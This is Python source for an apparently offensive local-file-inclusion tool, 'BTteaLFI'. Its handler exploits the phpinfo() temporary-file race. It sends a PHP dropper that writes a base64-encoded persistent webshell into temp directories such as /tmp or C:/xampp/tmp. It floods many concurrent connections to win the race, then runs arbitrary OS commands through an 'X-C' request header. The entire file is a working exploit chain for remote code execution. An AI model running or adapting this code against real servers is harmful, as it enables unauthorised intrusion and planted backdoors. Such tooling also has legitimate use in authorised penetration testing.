# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import re
import socket
import base64
import threading
from lib.connection import SSL_CONTEXT, create_socket
from lib.os_shell.base import BaseRceHandler
from lib.logger import random_string


class PhpinfoRaceHandler(BaseRceHandler):
    """OS-shell via phpinfo() temp file race condition.

    Re-runs the phpinfo race with a dropper payload that writes a
    persistent webshell to disk, then uses that webshell for all
    subsequent commands.
    """

    SHELL_DIRS_LINUX = ['/tmp', '/dev/shm', '/var/tmp']
    SHELL_DIRS_WINDOWS = ['C:/Windows/Temp', 'C:/xampp/tmp',
                          'C:/wamp/tmp', 'C:/wamp64/tmp']

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._shell_name = f'bttea_os_{random_string()}.php'
        self._shell_path = None

    def _detect_tmp_dir(self):
        payload = self.finding.payload or ''
        if '/' not in payload:
            return None
        clean = re.sub(r'^(\.\.[/\\])+', '', payload)
        if not clean.startswith('/') and not re.match(r'^[A-Za-z]:[\\/]', clean):
            clean = '/' + clean
        d = clean.rsplit('/', 1)[0]
        return d if d else None

    def setup(self):
        from lib.techniques.race_condition import RaceConditionTechnique
        from lib.target import ParsedURL

        cfg = self.config
        if cfg.suffix_ext:
            self.logger.debug(
                "phpinfo race handler: temp files have no "
                f"extension, include() appends '{cfg.suffix_ext}'")
            return False
        if not cfg.phpinfo:
            self.logger.debug("phpinfo race: no --phpinfo URL")
            return False

        rc = RaceConditionTechnique(cfg, self.client)

        if cfg.os_type == 'windows':
            shell_dirs = list(self.SHELL_DIRS_WINDOWS)
        else:
            shell_dirs = list(self.SHELL_DIRS_LINUX)

        if cfg.tmp_dir:
            shell_dirs = [cfg.tmp_dir]
        else:
            tmp_dir = self._detect_tmp_dir()
            if tmp_dir and tmp_dir not in shell_dirs:
                shell_dirs.insert(0, tmp_dir)
            elif tmp_dir and tmp_dir in shell_dirs:
                shell_dirs.remove(tmp_dir)
                shell_dirs.insert(0, tmp_dir)

        for func_name in self._get_available_exec_funcs():
            webshell_code = self._php_webshell(
                self.prefix_marker, self.suffix_marker,
                func_name, '$_SERVER["HTTP_X_C"]')
            webshell_b64 = base64.b64encode(
                webshell_code.encode()).decode()

            setup_marker = random_string()

            for shell_dir in shell_dirs:
                self._shell_name = (
                    f'bttea_os_{random_string()}.php')
                shell_path = f'{shell_dir}/{self._shell_name}'
                self.logger.debug(
                    f"writing webshell to {shell_path} via "
                    f"phpinfo race ({func_name})")

                dropper = (
                    f'<?php '
                    f'file_put_contents("{shell_path}",'
                    f'base64_decode("{webshell_b64}"));'
                    f'echo "{setup_marker}";'
                    f'?>')

                parsed = ParsedURL(cfg.phpinfo)
                raw = cfg.phpinfo_req
                extra_post = (raw.get('data', '')
                              if raw else '')
                boundary = f'BTteaLFI{random_string()}'
                body = rc._build_phpinfo_multipart(
                    boundary, dropper, extra_post)
                body_bytes = body.encode()

                uri = parsed.uri
                query = parsed.query or ''
                if query:
                    uri += '?' + query
                header_padding = rc.HEADER_PADDING
                pad = ('A' * header_padding
                       if header_padding else '')

                cookie_line = 'PHPSESSID=bttealfi'
                if pad and cfg.os_type != 'windows':
                    cookie_line += f'; pad={pad}'
                if raw and raw.get('cookie'):
                    cookie_line = (
                        f'{raw["cookie"]}; {cookie_line}')
                elif cfg.target.cookie:
                    cookie_line = (
                        f'{cfg.target.cookie}; {cookie_line}')

                extra_hdrs = ''
                if raw:
                    for k, v in raw.get('headers', {}).items():
                        lk = k.lower()
                        if lk in ('content-type',
                                   'content-length',
                                   'host', 'cookie',
                                   'connection'):
                            continue
                        extra_hdrs += f"{k}: {v}\r\n"
                for i in range(rc.EXTRA_HEADERS):
                    extra_hdrs += f"X-Pad-{i}: {pad}\r\n"

                if pad:
                    pad_hdrs = (
                        f"Accept: {pad}\r\n"
                        f"Accept-Language: {pad}\r\n"
                        f"User-Agent: {pad}\r\n"
                        f"Pragma: {pad}\r\n"
                        f"Referer: http://{parsed.netloc}"
                        f"/{pad}\r\n"
                        f"Cache-Control: {pad}\r\n"
                        f"Accept-Charset: {pad}\r\n"
                        f"Accept-Encoding: {pad}\r\n"
                    )
                else:
                    pad_hdrs = ''

                if pad and cfg.os_type != 'windows':
                    pad_query = (
                        f"{'&' if query else '?'}pad={pad}")
                else:
                    pad_query = ''

                headers = (
                    f"POST {uri}{pad_query} "
                    f"HTTP/1.1\r\n"
                    f"Host: {parsed.netloc}\r\n"
                    f"Cookie: {cookie_line}\r\n"
                    f"{pad_hdrs}"
                    f"{extra_hdrs}"
                    f"Content-Type: multipart/form-data; "
                    f"boundary={boundary}\r\n"
                    f"Content-Length: {len(body_bytes)}\r\n"
                    f"Connection: close\r\n"
                    f"\r\n"
                )
                req_bytes = headers.encode() + body_bytes

                self.logger.debug(
                    "calibrating tmp_name offset for "
                    "dropper...")
                offset, _tmp_dir = rc._calibrate_offset(
                    parsed, req_bytes)
                if offset is None:
                    self.logger.debug(
                        "could not find tmp_name in "
                        "phpinfo response")
                    return False

                won = self._race_dropper(
                    rc, parsed, req_bytes, offset,
                    setup_marker, dropper)
                if won == 'Q':
                    return False
                if not won:
                    continue

                self._shell_real_path = shell_path
                self._shell_path = self._lfi_path(shell_path)
                test_marker = random_string()
                output = self.execute(
                    f'echo {test_marker}')
                if output and test_marker in output:
                    self._exec_func = func_name
                    self.logger.info(
                        f"phpinfo race webshell using "
                        f"{func_name}()", bold=True)
                    return True
                self._shell_path = None
                self._shell_real_path = None

        self.logger.debug(
            "failed to write persistent webshell via "
            "phpinfo race")
        return False

    def _race_dropper(self, rc, parsed, req_bytes, offset, marker,
                       php_code=''):
        cfg = self.config
        max_attempts = cfg.race_count
        max_conc = rc.RACE_CONCURRENCY
        if cfg.os_type == 'windows':
            max_conc = 1
        concurrency = min(max_conc, max_attempts)
        found = threading.Event()
        read_only_flag = threading.Event()
        result_holder = [None]
        attempt_counter = [0]
        counter_lock = threading.Lock()

        def worker():
            while not found.is_set() and not read_only_flag.is_set():
                with counter_lock:
                    cur = attempt_counter[0] = attempt_counter[0] + 1
                    if cur > max_attempts:
                        return
                if cur % 50 == 1:
                    self.logger.debug(
                        f"phpinfo dropper race: "
                        f"{cur}/{max_attempts} attempts...")
                r = self._race_once(
                    rc, parsed, req_bytes, offset, marker,
                    php_code, read_only_flag)
                if r == 'Q':
                    found.set()
                    result_holder[0] = 'Q'
                    return
                if r:
                    found.set()
                    result_holder[0] = True
                    return

        threads = []
        for _ in range(concurrency):
            t = threading.Thread(target=worker, daemon=True)
            t.start()
            threads.append(t)
        for t in threads:
            while t.is_alive():
                t.join(timeout=2)
                if found.is_set() or read_only_flag.is_set():
                    break
            if found.is_set() or read_only_flag.is_set():
                break

        if result_holder[0] == 'Q':
            return 'Q'
        if read_only_flag.is_set():
            self.logger.info(
                "phpinfo race condition: target reads file "
                "content but does not execute PHP code "
                "(file_get_contents, not include)")
            return False
        if result_holder[0]:
            self.logger.info(
                f"phpinfo race condition: dropper delivered "
                f"(won on attempt {attempt_counter[0]})")
            return True
        return False

    def _race_once(self, rc, parsed, req_bytes, offset, marker,
                    php_code='', read_only_flag=None):
        cfg = self.config
        if cfg.os_type == 'windows':
            return self._race_once_win_scan(
                rc, parsed, req_bytes, offset, marker,
                php_code, read_only_flag)
        return self._race_once_rcvbuf(
            rc, parsed, req_bytes, offset, marker,
            php_code, read_only_flag)

    def _race_once_rcvbuf(self, rc, parsed, req_bytes, offset,
                           marker, php_code='',
                           read_only_flag=None):
        cfg = self.config
        target = cfg.target.parsed_url

        lfi_conns = []
        for _ in range(rc.LFI_THREADS):
            try:
                s = create_socket(
                    target.domain, target.port,
                    timeout=cfg.timeout,
                    target_is_ssl=(target.protocol == 'https'))
                if target.protocol == 'https':
                    s = SSL_CONTEXT.wrap_socket(
                        s, server_hostname=target.domain)
                lfi_conns.append(s)
            except (OSError, socket.timeout):
                pass
        if not lfi_conns:
            return False

        try:
            phpinfo_conn = create_socket(
                parsed.domain, parsed.port,
                timeout=cfg.timeout, rcvbuf=1024,
                target_is_ssl=(parsed.protocol == 'https'))
            if parsed.protocol == 'https':
                phpinfo_conn = SSL_CONTEXT.wrap_socket(
                    phpinfo_conn, server_hostname=parsed.domain)
        except (OSError, socket.timeout):
            for s in lfi_conns:
                s.close()
            return False

        try:
            phpinfo_conn.sendall(req_bytes)

            read_target = offset + 512
            data = b''
            while len(data) < read_target:
                try:
                    chunk = phpinfo_conn.recv(
                        read_target - len(data))
                except (socket.timeout, OSError):
                    break
                if not chunk:
                    break
                data += chunk

            tmp_name = rc._find_tmp_name(data)
            if not tmp_name:
                return False

            lfi_req = rc._build_lfi_request(
                tmp_name, self.parts, self.inject_idx,
                self.finding.http_method)

            return self._check_lfi(
                lfi_conns, lfi_req, marker, php_code,
                read_only_flag)
        except KeyboardInterrupt:
            return 'Q'
        finally:
            phpinfo_conn.close()
            for s in lfi_conns:
                try:
                    s.close()
                except OSError:
                    pass

    def _race_once_padding(self, rc, parsed, req_bytes, offset,
                            marker, php_code='',
                            read_only_flag=None):
        """Windows padding approach for dropper race.

        Uses header padding to extend PHP execution time and
        offset-based reading.  Only ~11 connections per attempt.
        """
        cfg = self.config
        target = cfg.target.parsed_url

        lfi_conns = []
        for _ in range(rc.LFI_THREADS_FLOOD):
            try:
                s = create_socket(
                    target.domain, target.port,
                    timeout=cfg.timeout,
                    target_is_ssl=(target.protocol == 'https'))
                if target.protocol == 'https':
                    s = SSL_CONTEXT.wrap_socket(
                        s, server_hostname=target.domain)
                lfi_conns.append(s)
            except (OSError, socket.timeout):
                pass
        if not lfi_conns:
            return False

        try:
            phpinfo_conn = create_socket(
                parsed.domain, parsed.port,
                timeout=cfg.timeout,
                target_is_ssl=(parsed.protocol == 'https'))
            if parsed.protocol == 'https':
                phpinfo_conn = SSL_CONTEXT.wrap_socket(
                    phpinfo_conn, server_hostname=parsed.domain)
        except (OSError, socket.timeout):
            for s in lfi_conns:
                s.close()
            return False

        try:
            phpinfo_conn.sendall(req_bytes)

            read_target = offset + 512
            data = b''
            while len(data) < read_target:
                try:
                    chunk = phpinfo_conn.recv(
                        read_target - len(data))
                except (socket.timeout, OSError):
                    break
                if not chunk:
                    break
                data += chunk

            tmp_name = rc._find_tmp_name(data)
            if not tmp_name:
                return False

            lfi_req = rc._build_lfi_request(
                tmp_name, self.parts, self.inject_idx,
                self.finding.http_method)

            return self._check_lfi(
                lfi_conns, lfi_req, marker, php_code,
                read_only_flag)
        except KeyboardInterrupt:
            return 'Q'
        finally:
            phpinfo_conn.close()
            for s in lfi_conns:
                try:
                    s.close()
                except OSError:
                    pass

    def _race_once_flood(self, rc, parsed, req_bytes, offset,
                          marker, php_code='',
                          read_only_flag=None):
        """Windows flood approach for dropper race."""
        cfg = self.config
        target = cfg.target.parsed_url
        flood_count = rc.FLOOD_CONNECTIONS
        lfi_count = rc.LFI_THREADS_FLOOD

        lfi_conns = []
        for _ in range(lfi_count):
            try:
                s = create_socket(
                    target.domain, target.port,
                    timeout=cfg.timeout,
                    target_is_ssl=(target.protocol == 'https'))
                if target.protocol == 'https':
                    s = SSL_CONTEXT.wrap_socket(
                        s, server_hostname=target.domain)
                lfi_conns.append(s)
            except (OSError, socket.timeout):
                pass
        if not lfi_conns:
            return False

        flood_conns = []
        for _ in range(flood_count):
            try:
                s = create_socket(
                    parsed.domain, parsed.port,
                    timeout=cfg.timeout,
                    target_is_ssl=(parsed.protocol == 'https'))
                if parsed.protocol == 'https':
                    s = SSL_CONTEXT.wrap_socket(
                        s, server_hostname=parsed.domain)
                flood_conns.append(s)
            except (OSError, socket.timeout):
                pass

        try:
            phpinfo_conn = create_socket(
                parsed.domain, parsed.port,
                timeout=cfg.timeout,
                target_is_ssl=(parsed.protocol == 'https'))
            if parsed.protocol == 'https':
                phpinfo_conn = SSL_CONTEXT.wrap_socket(
                    phpinfo_conn, server_hostname=parsed.domain)
        except (OSError, socket.timeout):
            for s in lfi_conns:
                s.close()
            for s in flood_conns:
                s.close()
            return False

        try:
            for s in flood_conns:
                try:
                    s.sendall(req_bytes)
                except OSError:
                    pass

            phpinfo_conn.sendall(req_bytes)

            data = b''
            tmp_name = None
            while len(data) < 200000:
                try:
                    chunk = phpinfo_conn.recv(65536)
                except (socket.timeout, OSError):
                    break
                if not chunk:
                    break
                data += chunk
                found = rc._find_tmp_name(data)
                if found:
                    tmp_name = found
                    break

            if not tmp_name:
                return False

            lfi_req = rc._build_lfi_request(
                tmp_name, self.parts, self.inject_idx,
                self.finding.http_method)

            return self._check_lfi(
                lfi_conns, lfi_req, marker, php_code,
                read_only_flag)
        except KeyboardInterrupt:
            return 'Q'
        finally:
            phpinfo_conn.close()
            for s in lfi_conns:
                try:
                    s.close()
                except OSError:
                    pass
            for s in flood_conns:
                try:
                    s.close()
                except OSError:
                    pass

    def _race_once_win_scan(self, rc, parsed, req_bytes, offset,
                             marker, php_code='',
                             read_only_flag=None):
        """Windows keep-alive scan approach for dropper race."""
        cfg = self.config
        target = cfg.target.parsed_url
        flood_count = rc.WIN_SCAN_FLOOD
        lfi_sockets = rc.WIN_SCAN_LFI_SOCKETS
        names_per_socket = rc.WIN_SCAN_NAMES_PER_SOCKET

        # calibrate
        cal_conn = None
        try:
            cal_conn = create_socket(
                parsed.domain, parsed.port, timeout=cfg.timeout,
                target_is_ssl=(parsed.protocol == 'https'))
            if parsed.protocol == 'https':
                cal_conn = SSL_CONTEXT.wrap_socket(
                    cal_conn, server_hostname=parsed.domain)
            cal_conn.sendall(req_bytes)
            cal_data = b''
            while True:
                chunk = cal_conn.recv(8192)
                if not chunk:
                    break
                cal_data += chunk
        except (OSError, socket.timeout):
            return False
        finally:
            if cal_conn:
                try:
                    cal_conn.close()
                except OSError:
                    pass

        cal_tmp = rc._find_tmp_name(cal_data)
        if not cal_tmp:
            return False
        m = re.search(r'php([0-9A-Fa-f]+)\.tmp', cal_tmp)
        if not m:
            return False
        base_hex = int(m.group(1), 16)
        tmp_dir = cal_tmp.rsplit('/', 1)[0] if '/' in cal_tmp else 'C:/xampp/tmp'

        flood_conns = []
        try:
            for _ in range(flood_count):
                try:
                    s = create_socket(
                        parsed.domain, parsed.port,
                        timeout=cfg.timeout,
                        target_is_ssl=(parsed.protocol == 'https'))
                    if parsed.protocol == 'https':
                        s = SSL_CONTEXT.wrap_socket(
                            s, server_hostname=parsed.domain)
                    s.sendall(req_bytes)
                    flood_conns.append(s)
                except (OSError, socket.timeout):
                    pass

            scan_start = (base_hex + 20) & 0xFFFF
            win_event = threading.Event()
            marker_b = marker.encode()
            php_tag_b = php_code.encode() if php_code else b''

            def _read_one_response(s):
                """Read one HTTP response on a keep-alive socket."""
                hdr_buf = b''
                while b'\r\n\r\n' not in hdr_buf:
                    chunk = s.recv(4096)
                    if not chunk:
                        return None
                    hdr_buf += chunk
                hdr_end = hdr_buf.index(b'\r\n\r\n') + 4
                body_start = hdr_buf[hdr_end:]
                cl = 0
                for line in hdr_buf[:hdr_end].split(b'\r\n'):
                    if line.lower().startswith(b'content-length:'):
                        cl = int(line.split(b':', 1)[1].strip())
                        break
                body = body_start
                while len(body) < cl:
                    chunk = s.recv(4096)
                    if not chunk:
                        break
                    body += chunk
                return body

            def scan_worker(start, count):
                if win_event.is_set():
                    return
                try:
                    s = create_socket(
                        target.domain, target.port, timeout=8,
                        target_is_ssl=(target.protocol == 'https'))
                    if target.protocol == 'https':
                        s = SSL_CONTEXT.wrap_socket(
                            s, server_hostname=target.domain)
                    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                except (OSError, socket.timeout):
                    return
                try:
                    for i in range(count):
                        if win_event.is_set():
                            break
                        val = (start + i) & 0xFFFF
                        name = f'{tmp_dir}/php{val:04X}.tmp'
                        lfi_req = rc._build_lfi_request(
                            name, self.parts, self.inject_idx,
                            self.finding.http_method)
                        lfi_req = lfi_req.replace(
                            b'Connection: close',
                            b'Connection: keep-alive')
                        try:
                            s.sendall(lfi_req)
                            body = _read_one_response(s)
                            if body is None:
                                break
                            if marker_b in body:
                                if php_tag_b and php_tag_b in body:
                                    if read_only_flag is not None:
                                        read_only_flag.set()
                                    return
                                win_event.set()
                                return
                        except (OSError, socket.timeout):
                            break
                finally:
                    try:
                        s.close()
                    except OSError:
                        pass

            threads = []
            for t in range(lfi_sockets):
                t_start = (scan_start + t * names_per_socket) & 0xFFFF
                th = threading.Thread(
                    target=scan_worker,
                    args=(t_start, names_per_socket),
                    daemon=True)
                th.start()
                threads.append(th)

            for th in threads:
                th.join(timeout=15)

            return win_event.is_set()

        except KeyboardInterrupt:
            return 'Q'
        finally:
            for s in flood_conns:
                try:
                    s.close()
                except OSError:
                    pass

    def _check_lfi(self, conns, lfi_req, marker,
                    php_code='', read_only_flag=None):
        found = threading.Event()
        marker_b = marker.encode()
        php_tag_b = php_code.encode() if php_code else b''

        def worker(sock):
            if found.is_set():
                return
            try:
                sock.settimeout(3)
                sock.sendall(lfi_req)
                data = b''
                while len(data) < 65536:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    data += chunk
                    if marker_b in data:
                        if php_tag_b and php_tag_b in data:
                            if read_only_flag is not None:
                                read_only_flag.set()
                            return
                        found.set()
                        return
            except (OSError, socket.timeout):
                pass

        threads = []
        for sock in conns:
            t = threading.Thread(target=worker, args=(sock,),
                                 daemon=True)
            t.start()
            threads.append(t)
        for t in threads:
            t.join(timeout=5)
        return found.is_set()

    def cleanup(self):
        if self._shell_real_path:
            self.logger.debug(
                f"removing webshell at {self._shell_real_path}")
            self.execute(f'rm -f {self._shell_real_path}')

    def execute(self, cmd):
        if not self._shell_path:
            return None
        resp = self._send_lfi(
            self._shell_path,
            extra_headers={'X-C': cmd})
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)
